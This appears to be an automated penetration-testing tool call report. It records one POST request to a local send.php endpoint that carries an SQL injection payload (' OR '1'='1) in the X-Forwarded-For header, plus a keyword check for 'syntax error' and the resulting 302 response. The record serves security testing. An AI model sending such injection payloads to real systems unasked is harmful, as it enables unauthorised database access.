# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-9
- **Identifier**: sendphp_header_sqli
- **Call ID**: 3Ksn0Oi6487UVffVmPtQrWWzjSb

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'X-Forwarded-For: '' OR ''1''=''1'
https: auto
keyword: syntax error
method: POST
post-params: fullname=test
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32859/send.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32859/send.php)
[info] request packet (291 bytes):
POST /send.php HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
X-Forwarded-For: ' OR '1'='1
Content-Length: 13
Content-Type: application/x-www-form-urlencoded

fullname=test
[info] remote 127.0.0.1:32859 is open
[info] dns: 246ns, connect: 497.527µs, server: 1.582927ms, total: 7.173266ms
[info] response: HTTP/1.1 302 Found (body size: 18568)
[info] response packet [size:18756] saved to /home/djx/yakit-projects/temp/http-response-3453643937.txt
[info] response packet too large (18756 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: syntax error
``````````

## STDERR

(empty)
